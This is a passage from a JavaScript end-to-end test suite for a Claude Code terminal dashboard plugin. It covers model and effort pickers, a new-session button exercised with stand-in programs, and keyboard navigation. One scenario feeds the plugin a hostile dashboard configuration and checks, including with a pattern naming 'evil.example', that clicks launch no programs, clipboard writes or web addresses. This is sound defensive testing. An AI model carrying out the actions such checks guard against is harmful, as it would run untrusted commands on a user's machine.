          const fits = choice === 'default' ? true : request.model.includes(choice) && medal === MEDAL_OF[choice]
          const entry = `${choice} → ${quote(picked.line)}, request ${request.model}, medal ${medal}${picked.said.length ? `, toast ${picked.said.map(quote).join(', ')}` : ''}`
          if (fits) taken.push(entry)
          else untaken.push(entry)
        }
        assert(taken.length > 0, `no choice was taken: ${untaken.join('; ')}`)
        return taken.join('; ')
      })
      for (const entry of untaken) t.finding('3d', `this build's /model did not take a name the band offers: ${entry}`)
      t.info('3e', `every press printed its own lines in the transcript (${quote('› Prompt from the claude-tui-dashboard plugin')} and the command), as $.command.run does`)
    },
  )
}

async function scenarioFE() {
  await scenario(
    'F',
    'fullscreen 190 x 50, mouse: the effort levels',
    { pluginDir: PLUGIN, ...WIDE, fullscreen: true },
    async (ctx, t) => {
      const { session } = ctx
      await session.waitForPrompt(30000)
      await session.waitFor(MEDAL, 15000)
      const dialAtStart = bar.dial(session).glyph
      const first = await turn(ctx, 'hi')
      await session.waitUntil(() => bar.dial(session).glyph === DIAL_OF[first.effort], 9000, `the dial ${DIAL_OF[first.effort]} after the first turn`)
      if (dialAtStart !== DIAL_OF[first.effort]) {
        t.finding(
          '4x',
          `until the first turn ends the dial shows "${dialAtStart}", not the session's level (${first.effort}, "${DIAL_OF[first.effort]}"): the mod learns the level only from a Stop hook`,
        )
      }

      await t.step('4a', 'a click on the dial opens the row of effort levels', async () => {
        const dial = bar.dial(session)
        const mark = session.debugText().length
        await session.click(dial.col, dial.row)
        await session.waitFor('effort: [ low ] [ medium ] [ high ] [ xhigh ] [ max ] [ × ]', 8000)
        await sleep(500)
        const ring = bar.ring(session)
        const focus = focusLines(session, mark)
        const row = bar.rows(session).find(r => r.isChoices)
        const close = session.find('[ × ]', { row: row.row })
        await session.click(close.col + 2, close.row)
        await session.waitForGone('effort: [', 8000)
        return `${quote(row.text.trim())}; the dial was "${dial.glyph}" (${first.effort}); after the click the ring is ${ring ? `on ${quote(ring.text)}` : 'nowhere'} (debug log about ui.focus: ${focus.join(' | ') || 'no line'})`
      })

      const target = first.effort === 'high' ? 'low' : 'high'
      await t.step('4b', `a click on [ ${target} ] changes the effort: the next request carries it and the dial shows it`, async () => {
        const picked = await pick(ctx, 'effort', target)
        await session.waitUntil(() => bar.dial(session).glyph === DIAL_OF[target], 9000, `the dial ${DIAL_OF[target]}`)
        const request = await turn(ctx, 'after-effort')
        assert(request.effort === target, `the request after the press carried effort ${JSON.stringify(request.effort)}`)
        await sleep(1500)
        const dial = bar.dial(session).glyph
        assert(dial === DIAL_OF[target], `after the turn the dial shows "${dial}"`)
        return `was ${first.effort} "${DIAL_OF[first.effort]}"; transcript ${quote(picked.line)}; request carried output_config.effort "${request.effort}"; dial "${dial}" before and after the turn`
      })

      const typed = target === 'low' ? 'medium' : 'low'
      let dialBeforeTurn = null
      await t.step('4c', `/effort ${typed} typed by hand: the next request carries it, and the dial follows when that turn ends`, async () => {
        await session.waitForPrompt()
        await session.submit(`/effort ${typed}`)
        await session.waitFor(new RegExp(`Set effort level to ${typed}`), 15000)
        await session.waitForPrompt()
        await sleep(6000)
        dialBeforeTurn = bar.dial(session).glyph
        const began = Date.now()
        const request = await turn(ctx, 'after-typed-effort')
        assert(request.effort === typed, `the request carried effort ${JSON.stringify(request.effort)}`)
        await session.waitUntil(() => bar.dial(session).glyph === DIAL_OF[typed], 9000, `the dial ${DIAL_OF[typed]} after the turn`)
        return `request carried "${request.effort}"; dial "${DIAL_OF[typed]}" ${Date.now() - began} ms after the prompt was sent; before that turn, 6 s after the command, it still showed "${dialBeforeTurn}"`
      })
      t.info('4g', `for information: after /effort ${typed} the temp configuration's settings.json is ${settingsNow(session)} (the key \`modelSettings.<model id>.effortLevel\`; .claude.json holds no such key)`)
      if (dialBeforeTurn !== null && dialBeforeTurn !== DIAL_OF[typed]) {
        t.finding('4d', `a level set outside the band shows on the dial only after the next turn ends: for one whole refresh and more the dial said "${dialBeforeTurn}" while the session was on ${typed}`)
      }

      const others = []
      const refused = []
      await t.step('4e', 'the other levels, each once from the band', async () => {
        for (const level of ['xhigh', 'max', 'medium', 'low']) {
          const picked = await pick(ctx, 'effort', level)
          const request = await turn(ctx, `after-${level}`)
          await sleep(1200)
          const dial = bar.dial(session).glyph
          const entry = `${level} → request "${request.effort}", dial "${dial}"${picked.said.length ? `, toast ${picked.said.map(quote).join(', ')}` : ''}`
          if (request.effort === level && dial === DIAL_OF[level]) others.push(entry)
          else refused.push(`${entry}, transcript ${quote(picked.line)}`)
        }
        assert(others.length > 0, `no level was taken: ${refused.join('; ')}`)
        return others.join('; ')
      })
      for (const entry of refused) t.finding('4f', `a level the band offers was not what the next request carried: ${entry}`)
    },
  )
}

async function scenarioFS() {
  const realDialog = ['zenity', 'kdialog'].map(name => standins.onPath(name)).find(Boolean)
  await scenario(
    'F',
    'fullscreen 190 x 50, mouse: a 🆕 mark that starts a session (the shipped bar plus one widget)',
    {
      pluginDir: PLUGIN,
      ...WIDE,
      fullscreen: true,
      prepare: dirs => {
        writeBar(dirs, manifest => {
          const items = manifest.rows[1].items
          const at = items.findIndex(item => item.id === 'cwd')
          items.splice(at + 1, 0, { sep: 'space' }, { id: 'newsession', action: '{workspace.newSessionUrl}', atoms: [{ label: '🆕', width: 2 }] })
        })
        installStandIns({ ...OPENERS, ...TERMINAL, ...CLAUDE })(dirs)
      },
    },
    async (ctx, t) => {
      const { session } = ctx
      const bin = session.dirs.bin
      await t.step('8a', 'the person\'s own dashboard.json is used: the 🆕 mark is drawn in the band', async () => {
        await session.waitForPrompt(30000)
        const mark = await session.waitUntil(() => bar.inBand(session, '🆕'), 15000, 'the 🆕 mark')
        return `at column ${mark.col}, row ${mark.row}, after 📁`
      })
      if (!HAS_STANDINS) {
        t.notRun('8b', `the dialog and the terminal the handler starts cannot be replaced by stand-ins on ${process.platform}: a person has to answer the dialog (see the README)`)
        return
      }
      const click = async () => {
        const mark = bar.inBand(session, '🆕')
        const pressed = bar.presses(session).length
        await session.click(mark.col, mark.row)
        await bar.waitPress(session, 'newsession:0', pressed, 20000)
      }

      if (realDialog) {
        t.notRun('8b', `with no dialog tool: this machine has one (${realDialog}), and the test will not open a real dialog`)
      } else {
        await t.step('8b', 'with no dialog tool on the machine the handler refuses, nothing is started, and the person is told', async () => {
          const calls = standins.calls(bin).length
          const said = bar.toasts(session).length
          const logged = handlerLog(session).length
          await click()
          const told = await bar.told(session, said, 5000)
          const started = standins.calls(bin).slice(calls)
          assert(started.length === 0, `a program was started: ${started.map(call => call.name).join(', ')}`)
          assert(told.said.length > 0, 'the person was told nothing')
          return `handler log: ${quote(handlerLog(session).slice(logged).join(' | '))}; programs started: none; ${describeTold(told)}`
        })
        t.finding('8c', 'the refusal toast is "spawn: not done (exit 1)": it does not say that the reason is a missing dialog tool (zenity or kdialog), nor what to do')
      }

      await t.step('8d', 'with a dialog tool that answers Cancel: the question names the folder, and no terminal is started', async () => {
        standins.install(bin, { zenity: { exit: 1 } })
        const calls = standins.calls(bin).length
        const said = bar.toasts(session).length
        await click()
        await sleep(800)
        const started = standins.calls(bin).slice(calls)
        const dialog = started.find(call => call.name === 'zenity')
        assert(dialog, 'the dialog tool was not started')
        const text = dialog.argv.find(arg => arg.startsWith('--text=')) || ''
        assert(text.includes(session.dirs.project), `the question does not name the folder: ${text}`)
        assert(!started.some(call => call.name in TERMINAL), 'a terminal was started')
        return `zenity --question … ${quote(text)} answered 1; no terminal started; ${toastText(bar.toasts(session).slice(said))}`
      })

      await t.step('8e', 'with a dialog tool that answers Run: a terminal is started, and in it the handler starts `claude` in the working folder', async () => {
        fs.rmSync(path.join(bin, 'zenity.exit'), { force: true })
        const calls = standins.calls(bin).length
        const logged = handlerLog(session).length
        await click()
        const terminal = await session.waitUntil(
          () => standins.calls(bin).slice(calls).find(call => call.name in TERMINAL),
          15000,
          'the stand-in terminal to be started',
        )
        const [program, script, flag, token] = terminal.argv
        assert(path.basename(script) === 'claudectl-handler.js' && flag === '--session', `unexpected command: ${terminal.argv.join(' ')}`)
        // The token is the handler's own packing of the folder and the prompt.
        const { unpackSession } = require(path.join(session.pluginDirs[0], 'statusline', 'claudectl-handler.js'))
        const packed = unpackSession(token)
        assert(packed.dir === session.dirs.project, `the token names ${packed.dir}, the session runs in ${session.dirs.project}`)
        assert(packed.prompt === null, `the token carries a prompt: ${packed.prompt}`)
        // The stand-in terminal ran that command, as a terminal would: the
        // handler's session mode, which starts `claude` (here a stand-in).
        const started = standins.calls(bin).slice(calls).find(call => call.name === 'claude')
        assert(started, 'the handler\'s session mode did not start claude')
        assert(started.cwd === session.dirs.project, `claude was started in ${started.cwd}`)
        assert(started.argv.length === 0, `claude was given arguments: ${started.argv.join(' ')}`)
        return (
          `zenity answered 0; ${terminal.name} was started with ${path.basename(program)} ${path.basename(script)} --session <token>; ` +
          `the token unpacks to ${JSON.stringify(packed)}; run by the stand-in terminal, that command started \`claude\` with no arguments in ${started.cwd}; ` +
          `handler log: ${quote(handlerLog(session).slice(logged).join(' | '))}`
        )
      })
      t.info('8f', 'stand-ins took the place of the dialog, the terminal window and the new `claude`: no window was opened and no second session was started')
    },
  )
}

async function scenarioFD() {
  // The switches the handlers' and the engine's own tests use, left in a
  // person's environment: the mod blanks them for every program it starts.
  const switches = {
    CLAUDECTL_DRYRUN: '1',
    CLAUDECTL_OS: 'darwin',
    CLAUDECTL_LAUNCHER: 'xterm',
    CLAUDECTL_CODE: path.join(PLUGIN, 'no-such-code'),
    CLAUDECTL_PLATFORM: 'windows',
  }
  await scenario(
    'F',
    'fullscreen 190 x 50, mouse: a session whose environment holds CLAUDECTL_DRYRUN=1 and the other test switches',
    { pluginDir: PLUGIN, ...WIDE, fullscreen: true, prepare: installStandIns({ ...OPENERS }), env: switches },
    async (ctx, t) => {
      const { session } = ctx
      await session.waitForPrompt(30000)
      await session.waitUntil(() => bar.folder(session), 15000, 'the folder mark')
      if (!HAS_STANDINS) {
        t.notRun('7c', `whether the folder was really opened is read from stand-in programs, which ${process.platform} has none of`)
        return
      }
      await t.step('7c', 'with CLAUDECTL_DRYRUN=1 in the session\'s environment a click on 📁 still really opens the folder', async () => {
        const mark = bar.folder(session)
        const calls = standins.calls(session.dirs.bin).length
        const said = bar.toasts(session).length
        await session.click(mark.col, mark.row)
        const seen = await openEffect(session, session.dirs.project, calls)
        const log = handlerLog(session)
        assert(log.some(line => line.startsWith('open')), 'the handler wrote no log line (a dry run writes none)')
        return (
          `the child was started with ${Object.entries(switches).map(([name, value]) => `${name}=${name === 'CLAUDECTL_CODE' ? '<a missing file>' : value}`).join(' ')}; ` +
          `${seen}; handler log: ${quote(log.join(' | '))}; ${toastText(bar.toasts(session).slice(said))}`
        )
      })
      await t.step('7d', 'the engine and the handler are both started in the plugin\'s own folder', async () => {
        const folders = processFolders(session)
        const distinct = [...new Set(folders)]
        assert(distinct.length === 1 && distinct[0] === session.pluginDirs[0], `started in: ${distinct.join(', ')}`)
        const runs = processRuns(session)
        const helpers = [...new Set(standins.calls(session.dirs.bin).map(call => call.cwd))]
        return (
          `${folders.length} runs (${runs.filter(run => run.chars > 0).length} of the engine, ${runs.filter(run => run.chars === 0).length} of the handler), every one in ${distinct[0]} ` +
          `(the plugin copy; the session's working folder is ${session.dirs.project}); the handler starts its own helpers in ${helpers.join(', ')}`
        )
      })
    },
  )
}

async function scenarioFH() {
  await scenario(
    'F',
    'fullscreen 190 x 50, mouse: a hostile dashboard.json',
    {
      pluginDir: PLUGIN,
      ...WIDE,
      fullscreen: true,
      prepare: dirs => {
        writeBar(dirs, manifest => {
          const items = []
          for (const [label, action] of HOSTILE) {
            if (items.length > 0) items.push({ sep: 'space' })
            items.push({ id: label.toLowerCase(), action, atoms: [{ label, width: 2 }] })
          }
          manifest.rows = [manifest.rows[0], { budget: 150, items }]
        })
        installStandIns({ ...OPENERS, ...TERMINAL, ...CLAUDE, ...CLIPBOARD_TOOLS, zenity: {} })(dirs)
      },
    },
    async (ctx, t) => {
      const { server, session } = ctx
      const bin = session.dirs.bin
      const last = HOSTILE[HOSTILE.length - 1][0]
      await session.waitForPrompt(30000)
      await session.waitUntil(() => bar.inBand(session, last), 15000, 'the hostile marks')
      const first = await turn(ctx, 'hi')

      // Which marks the engine can focus: those are the Buttons.
      const buttons = []
      await t.step('9a', `which of the ${HOSTILE.length} hostile marks are drawn as Buttons at all`, async () => {
        await session.keys('ctrl+x', 'tab')
        const seen = new Set()
        for (let i = 0; i < 30; i++) {
          await sleep(120)
          const ring = bar.ring(session)
          const id = ring === null ? '' : `${ring.row}:${ring.col}`
          if (seen.has(id)) break
          seen.add(id)
          if (ring !== null && /^H[0-9A-Z]$/.test(ring.text)) buttons.push(ring.text)
          await session.key('tab')
        }
        await session.key('esc')
        const text = HOSTILE.map(([label, action]) => `${label} ${action} → ${buttons.includes(label) ? 'BUTTON' : 'plain text'}`)
        return text.join('; ')
      })
      for (const [label, action, what, mustBePlain] of HOSTILE) {
        if (mustBePlain && buttons.includes(label)) t.finding('9a', `${label} (${what}: ${action}) is drawn as a Button; it should be plain text`)
      }

      if (!HAS_STANDINS) {
        t.notRun('9b', `what a click starts is read from stand-in programs, which ${process.platform} has none of: the clicks were not made`)
        return
      }
      const ran = []
      await t.step('9b', 'a click on each mark: what ran, what reached the clipboard, and what the person is told', async () => {
        const outcomes = []
        for (const [label] of HOSTILE) {
          const mark = bar.inBand(session, label)
          const calls = standins.calls(bin).length
          const said = bar.toasts(session).length
          const logged = handlerLog(session).length
          const pressed = bar.presses(session).length
          const requests = server.requests.length
          const writes = session.clipboardWrites().length
          await session.click(mark.col, mark.row)
          await sleep(buttons.includes(label) ? 2500 : 700)
          const started = standins.calls(bin).slice(calls)
          const toasts = bar.toasts(session).slice(said)
          const logLines = handlerLog(session).slice(logged)
          const press = bar.presses(session).slice(pressed)
          const copied = session.clipboardWrites().slice(writes)
          assert(server.requests.length === requests, `the click on ${label} sent a request to the model server`)
          assert(copied.length === 0, `the click on ${label} wrote ${quote(copied.map(write => write.text).join(' '))} to the clipboard`)
          assert(buttons.includes(label) || (started.length === 0 && toasts.length === 0 && press.length === 0), `${label} is plain text, yet a click did something`)
          if (started.length > 0) ran.push({ label, started })
          outcomes.push(
            `${label}: ${press.length ? 'pressed' : 'no press'}` +
              `${toasts.length ? `, toast ${toasts.map(quote).join(', ')}` : ''}` +
              `${logLines.length ? `, handler log ${quote(logLines.join(' | '))}` : ''}` +
              `, programs started: ${started.map(call => `${call.name} ${call.argv[call.argv.length - 1] || call.argv[call.argv.length - 2]}`).join(' + ') || 'none'}`,
          )
        }
        await session.key('esc')
        return outcomes.join('; ')
      })
      for (const { label, started } of ran) {
        const action = HOSTILE.find(([name]) => name === label)[1]
        t.finding(
          '9c',
          `${label} (${action}) is a Button and its click STARTED PROGRAMS: ${started.map(call => `${call.name} ${call.argv.filter(arg => !arg.startsWith('--')).slice(-2).join(' ')}`).join(' → ')}`,
        )
      }

      await t.step('9d', 'afterwards: model and effort unchanged, nothing on the clipboard, no address opened, no session started, nothing compacted', async () => {
        const request = await turn(ctx, 'after-hostile')
        assert(request.model === first.model, `the model changed from ${first.model} to ${request.model}`)
        assert(request.effort === first.effort, `the effort changed from ${first.effort} to ${request.effort}`)
        assert(server.compactions().length === 0, 'a compaction request was sent')
        const all = standins.calls(bin)
        assert(!all.some(call => call.name in TERMINAL), 'a terminal was started')
        assert(!all.some(call => call.name === 'zenity'), 'a dialog was shown')
        assert(!all.some(call => call.name === 'claude'), 'a session was started')
        assert(!all.some(call => call.name in CLIPBOARD_TOOLS), 'a clipboard program was started')
        assert(!all.some(call => call.argv.some(arg => /evil\.example|https?:/i.test(arg))), 'an opener was started with a web address')
        assert(session.clipboardWrites().length === 0, 'something was written to the clipboard')
        return `request still named ${request.model} with effort ${request.effort}; 0 clipboard writes (OSC 52) and no clipboard program; no opener was given a web address; no dialog, no terminal and no \`claude\` stand-in was started; 0 compaction requests`
      })
    },
  )
}

// ---------------------------------------------------------------------------
// G: main screen, keyboard only
// ---------------------------------------------------------------------------

async function scenarioG() {
  await scenario(
    'G',
    'main screen (no mouse), keyboard only, 190 x 50',
    { pluginDir: PLUGIN, ...WIDE, fullscreen: false },
    async (ctx, t) => {
      const { server, session } = ctx
      await session.waitForPrompt(30000)
      const modes = session.modes()
      assert(!modes.altScreen && modes.mouse === 'none', 'this is not the main screen')
      const first = await turn(ctx, 'hi')
      await turn(ctx, 'two')
      await session.waitUntil(() => bar.gauge(session), 10000, 'the gauge in the band')
      const isGaugeStop = text => /[▁▂▃▄▅▆▇█]/.test(text) || /^\d+%$/.test(text)

      const stops = []
      await t.step(1, 'ctrl+x tab gives the band the keyboard on its first mark, and tab walks every Button', async () => {
        await session.keys('ctrl+x', 'tab')
        for (let i = 0; i < 24; i++) {
          await sleep(140)
          const ring = bar.ring(session)
          assert(ring !== null, `no focus ring after ${i} tab presses`)
          if (stops.length > 0 && ring.row === stops[0].row && ring.col === stops[0].col) break
          stops.push(ring)
          await session.key('tab')
        }
        await session.key('esc')
        assert(MEDAL.test(stops[0].text), `the first stop is ${quote(stops[0].text)}, not the medal`)
        return `tab presses after ctrl+x tab → mark: ${stops.map((stop, i) => `${i} ${stop.text}`).join(', ')}; then the ring wraps to the medal`
      })
      const gaugeStops = stops.filter(stop => isGaugeStop(stop.text))
      if (gaugeStops.length === 1) {
        await t.step(2, 'the gauge is one tab stop', async () => `${quote(gaugeStops[0].text)}: glyph, blank and percentage are one Button; the bar has ${stops.length} stops`)
      } else {
        t.finding(2, `the gauge is ${gaugeStops.length} tab stops (${gaugeStops.map(stop => quote(stop.text)).join(' and ')})`)
      }

      await t.step(3, 'the ring stays on its mark while the band redraws every 5 seconds', async () => {
        await session.keys('ctrl+x', 'tab', 'tab')
        await sleep(200)
        const start = bar.ring(session)
        assert(start !== null, 'no focus ring')
        const clocks = new Set()
        const rings = new Set()
        for (let i = 0; i < 24; i++) {
          const clock = /⏱ +\S+/.exec(session.screenText())
          if (clock) clocks.add(clock[0])
          const ring = bar.ring(session)
          rings.add(ring === null ? 'lost' : `${ring.text}@${ring.col}`)
          await sleep(500)
        }
        await session.key('esc')
        assert(clocks.size >= 2, `the band did not redraw in 12 s (clock: ${[...clocks].join(', ')})`)
        assert(rings.size === 1 && !rings.has('lost'), `the ring moved: ${[...rings].join(' → ')}`)
        return `ring on ${quote(start.text)} for 12 s across ${clocks.size - 1} redraws (clock ${[...clocks].join(' → ')})`
      })

      // A press that opens a row moves the ring into it ($.ui.focus).
      const currentModel = Object.keys(MEDAL_OF).find(name => first.model.includes(name))
      await t.step(4, 'Enter on a mark that opens a row moves the ring INTO the row: medal, dial and gauge', async () => {
        const seen = []
        for (const [name, tabs, row, expected] of [
          ['medal', 0, 'model: [', `[ ${currentModel} ]`],
          ['dial', 1, 'effort: [', `[ ${first.effort} ]`],
          ['gauge', 2, 'compact: [', '[ compact now ]'],
        ]) {
          await session.key('esc')
          const mark = session.debugText().length
          await session.keys('ctrl+x', 'tab', ...Array(tabs).fill('tab'))
          await sleep(200)
          const before = bar.ring(session)
          await session.key('enter')
          await session.waitFor(row, 8000)
          const ring = await ringInRow(session, expected, mark)
          const lines = focusLines(session, mark)
          seen.push(`${name} (ring on ${quote(before ? before.text : '?')}), Enter → ring on ${quote(ring.text)}, debug log ${quote(lines[lines.length - 1] || '')}`)
        }
        // The compact row is open, the ring on "compact now": × is the next stop.
        await session.key('tab')
        await sleep(200)
        const onClose = bar.ring(session)
        await session.key('enter')
        await session.waitForGone('compact: [', 8000)
        await session.key('esc')
        assert(server.compactions().length === 0, 'a compaction request was sent')
        return `${seen.join('; ')}; then tab → ${quote(onClose ? onClose.text : '?')}, Enter closed the row, nothing sent`
      })

      const target = currentModel === 'sonnet' ? 'opus' : 'sonnet'
      await t.step(5, `medal, Enter, move to [ ${target} ], Enter: the next request names that model`, async () => {
        const mark = session.debugText().length
        await session.keys('ctrl+x', 'tab')
        await session.key('enter')
        await session.waitFor('model: [ haiku ]', 8000)
        const start = await ringInRow(session, `[ ${currentModel} ]`, mark)
        // From the current model's Button: back with shift+tab, else on with tab.
        let moves = ''
        for (const [key, most] of [
          ['shift+tab', 4],
          ['tab', 30],
        ]) {
          let count = 0
          while (count < most && bar.ring(session) && bar.ring(session).text !== `[ ${target} ]`) {
            await session.key(key)
            await sleep(120)
            count += 1
          }
          if (count > 0) moves += `${moves === '' ? '' : ', then '}${count} × ${key}`
          if (bar.ring(session) && bar.ring(session).text === `[ ${target} ]`) break
        }
        assert(bar.ring(session) && bar.ring(session).text === `[ ${target} ]`, `[ ${target} ] was never focused`)
        const pressed = bar.presses(session).length
        await session.key('enter')
        let asked = false
        const deadline = Date.now() + 25000
        for (;;) {
          await session.settled()
          if (bar.presses(session).slice(pressed).some(press => press.key === `pick:model:${target}`)) break
          if (!asked && session.has('Switch model?')) {
            asked = true
            await sleep(250)
            await session.key('enter')
          }
          assert(Date.now() < deadline, 'the press did not settle within 25 s')
          await sleep(60)
        }
        await session.waitForPrompt()
        const ringAfter = bar.ring(session)
        const request = await turn(ctx, 'after-keys')
        assert(request.model.includes(target), `the request named ${request.model}`)
        return (
          `Enter on the medal opened the row with the ring on ${quote(start.text)}; ${moves} to [ ${target} ]; ` +
          `${asked ? '"Switch model?" answered with Enter; ' : ''}request named ${request.model}; medal ${bar.medal(session).text}; afterwards the ring is ${ringAfter ? `on ${quote(ringAfter.text)}` : 'gone (the keyboard is back at the prompt)'}`
        )
      })

      let ringAfterCompact
      await t.step(6, 'the gauge with Enter, then Enter on "compact now": a compaction request reaches the server', async () => {
        await session.waitUntil(() => bar.gauge(session), 10000, 'the gauge in the band')
        const mark = session.debugText().length
        await session.keys('ctrl+x', 'tab', 'tab', 'tab')
        await sleep(200)
        const ring = bar.ring(session)
        assert(ring !== null && isGaugeStop(ring.text), `the ring is on ${quote(ring ? ring.text : 'nothing')}, not the gauge`)
        await session.key('enter')
        await session.waitFor('compact: [ compact now ]', 8000)
        await ringInRow(session, '[ compact now ]', mark)
        const from = server.requests.length
        const said = bar.toasts(session).length
        await session.key('enter')
        const compaction = await server.waitFor(r => r.isCompaction, 30000, from)
        const told = await bar.told(session, said, 15000)
        await session.waitForGone('compact: [', 10000)
        await sleep(800)
        ringAfterCompact = bar.ring(session)
        await session.key('esc')
        return `2 tab presses to the gauge ${quote(ring.text)}, Enter, Enter; compaction request for ${compaction.model} with ${compaction.messageCount} messages; ${describeTold(told)}`
      })
      if (ringAfterCompact) {
        t.finding(7, `after the compaction the row is closed and the gauge is a placeholder, so both Buttons are gone and the ring moved to ${quote(ringAfterCompact.text)}: one more Enter there presses that mark instead`)
      } else {
        t.info(7, 'after the compaction the ring is gone: the keyboard is back at the prompt')
      }
    },
  )
}

// ---------------------------------------------------------------------------
// H: narrow terminals
// ---------------------------------------------------------------------------

async function scenarioH() {
  await scenario(
    'H',
    'narrow terminals: 100 x 40, then the same session at 60 x 40 (fullscreen, mouse)',
    { pluginDir: PLUGIN, cols: 100, rows: 40, fullscreen: true, preparePlugin: tapEngine, prepare: installStandIns({ ...OPENERS }) },
    async (ctx, t) => {
      const { session } = ctx
      await session.waitForPrompt(30000)
      await turn(ctx, 'hi')
      await session.waitUntil(() => bar.gauge(session), 10000, 'the gauge in the band')

      // The band's rows hold what the engine laid out, nothing lost at a wrap.
      const whole = async columns => {
        let drawn = []
        let expected = []
        const deadline = Date.now() + 12000
        for (;;) {
          await session.settled()
          const layouts = engineCalls(session).filter(call => call.args[0] === '--layout')
          expected = layoutShape(JSON.parse(layouts[layouts.length - 1].stdout))
          const rows = bar.rows(session).filter(row => !row.isChoices)
          drawn = rows.flatMap(row => shape(row.text))
          if (drawn.join(' ') === expected.join(' ')) {
            const box = session.promptBox()
            assert(box !== null && box.row > rows[rows.length - 1].row, 'the band reaches the prompt box')
            const widest = Math.max(...rows.map(row => row.text.length))
            return `${rows.length} rows (screen rows ${rows[0].row}-${rows[rows.length - 1].row}, prompt box on row ${box.row}); all ${expected.length} marks of the layout are drawn, in order; longest row ${widest} of ${columns} cells`
          }
          if (Date.now() > deadline) {
            throw new Error(`the band does not hold the layout. Drawn: ${drawn.join(' ')} | laid out: ${expected.join(' ')}`)
          }
          await sleep(250)
        }
      }
      const clicks = async () => {
        const name = bar.sessionName(session)
        const writes = session.clipboardWrites().length
        await session.click(name.col + 1, name.row)
        const write = await session.waitUntil(() => session.clipboardWrites()[writes], 8000, 'a clipboard write')
        assert(write.text === transcriptIds(session)[0], `the click copied ${quote(write.text)}`)
        const folder = bar.folder(session)
        const calls = standins.calls(session.dirs.bin).length
        await session.click(folder.col, folder.row)
        if (HAS_STANDINS) await openEffect(session, session.dirs.project, calls)
        const first = bar.rows(session)[0].row
        return `session name on band row ${name.row - first + 1} copied the session id; 📁 on band row ${folder.row - first + 1} ${HAS_STANDINS ? 'reached the opener with the working folder' : 'was pressed'}`
      }

      await t.step(1, '100 columns: the band wraps, nothing is cut off, and it stays clear of the prompt', () => whole(100))
      await t.step(2, '100 columns: a click on a mark in a wrapped line presses that mark', clicks)

      session.resize(60, 40)
      await sleep(1500)
      await session.waitForPrompt()
      const rows60 = { count: 0 }
      await t.step(3, '60 columns (the same session, resized): the band wraps again, nothing is cut off', async () => {
        const detail = await whole(60)
        rows60.count = bar.rows(session).length
        return detail
      })
      await t.step(4, '60 columns: a click on a mark in a wrapped line presses that mark', clicks)
      await t.step(5, '60 columns: the model choices wrap too, and a choice on their second line can be clicked', async () => {
        const medal = bar.medal(session)
        await session.click(medal.col, medal.row)
        await session.waitFor('[ × ]', 8000)
        const choices = bar.rows(session).filter(row => row.isChoices || /^\[ /.test(row.text))
        const close = session.find('[ × ]')
        await session.click(close.col + 2, close.row)
        await session.waitForGone('model: [', 8000)
        return `the choices took ${choices.length} rows (${choices.map(row => quote(row.text.trim())).join(' / ')}); [ × ] on the last one closed them`
      })
      const lone = bar.rows(session).filter(row => /^[◐◓◑◒]\s*$/.test(row.text))
      t.finding(
        6,
        `at 60 columns the band takes ${rows60.count} of the terminal's 40 rows` +
          (lone.length > 0 ? `, ${lone.length} of them holding nothing but a placeholder mark` : '') +
          '; with the model choices open it takes two more',
      )
    },
  )
}

// ---------------------------------------------------------------------------
// I: with a status line command configured too
// ---------------------------------------------------------------------------

async function scenarioI() {
  await scenario(
    'I',
    'the band and today\'s status line together (statusLine set as the activate skill sets it)',
    {
      pluginDir: PLUGIN,
      ...WIDE,
      fullscreen: true,
      preparePlugin: tapEngine,
      settings: dirs => ({
        statusLine: { type: 'command', command: `node "${path.join(dirs.plugins, path.basename(PLUGIN), 'statusline', 'statusline.js')}"` },
      }),
    },
    async (ctx, t) => {
      const { session } = ctx
      await session.waitForPrompt(30000)
      const request = await turn(ctx, 'hi')
      await session.waitUntil(() => bar.gauge(session), 10000, 'the gauge in the band')
      await sleep(1500)

      const statusRows = () => {
        const box = session.promptBox()
        return session
          .screen()
          .map((text, i) => ({ row: i + 1, text }))
          .filter(line => line.row > box.row + 1 && line.text.trim() !== '' && !/auto mode|shift\+tab|for agents/.test(line.text))
      }

      await t.step(1, 'both are drawn: the band above the prompt box, the status line under it', async () => {
        const band = bar.rows(session)
        const status = statusRows()
        assert(band.length > 0, 'the band is not drawn')
        assert(status.length > 0 && MEDAL.test(status[0].text), 'the status line is not drawn under the prompt')
        return `band: ${band.length} rows (${band[0].row}-${band[band.length - 1].row}); status line: ${status.length} rows (${status[0].row}-${status[status.length - 1].row}); prompt box on row ${session.promptBox().row}`
      })

      await t.step(2, 'the status line shows what `node statusline.js` printed for the payload Claude Code gave it', async () => {
        let printed = []
        let drawn = []
        let payload = {}
        const deadline = Date.now() + 15000
        for (;;) {
          await session.settled()
          const runs = engineCalls(session).filter(call => call.args.length === 0)
          assert(runs.length > 0, 'the status line command was never run')
          const last = runs[runs.length - 1]
          payload = JSON.parse(last.stdin)
          printed = stripAnsi(last.stdout).split(/\r?\n/).filter(line => line.trim() !== '').map(line => line.trim().split(/\s+/))
          drawn = statusRows().map(line => line.text.trim().split(/\s+/))
          if (printed.length === drawn.length && printed.every((tokens, i) => tokens.join(' ') === drawn[i].join(' '))) break
          if (Date.now() > deadline) {
            throw new Error(`the status line on screen is not the command's output. Screen: ${drawn.map(tokens => tokens.join(' ')).join(' / ')} | printed: ${printed.map(tokens => tokens.join(' ')).join(' / ')}`)
          }
          await sleep(250)
        }
        assert(payload.model.id === request.model, `the payload names ${payload.model.id}, the request ${request.model}`)
        return `${printed.length} rows, every mark the same, for a payload with model ${payload.model.id}, effort ${payload.effort && payload.effort.level}, session ${String(payload.session_id).slice(0, 8)}; row 1 begins ${quote(printed[0].slice(0, 4).join(' '))}`
      })

      const band = bar.rows(session)
      const status = statusRows()
      const calls = engineCalls(session)
      const modPayload = JSON.parse(calls.filter(call => call.args[0] === '--layout').pop().stdin)
      const linePayload = JSON.parse(calls.filter(call => call.args.length === 0).pop().stdin)
      t.finding(
        3,
        `both at once is the same bar twice: ${band.length} + ${status.length} = ${band.length + status.length} rows around the prompt, the same marks in the same order ` +
          `(band row 1 begins ${quote(compact(band[0].text).slice(0, 16))}, status line row 1 ${quote(compact(status[0].text).slice(0, 16))})`,
      )
      const bandGauge = bar.gauge(session)
      const statusGauge = GAUGE.exec(status[0].text)
      if (bandGauge && statusGauge && bandGauge.text !== statusGauge[0]) {
        t.finding(
          4,
          `the two disagree on the context gauge at the same moment: band ${quote(bandGauge.text)}, status line ${quote(statusGauge[0])}. ` +
            `Claude Code gives the status line context_window ${JSON.stringify({ used_percentage: linePayload.context_window.used_percentage, total_input_tokens: linePayload.context_window.total_input_tokens, context_window_size: linePayload.context_window.context_window_size })} ` +
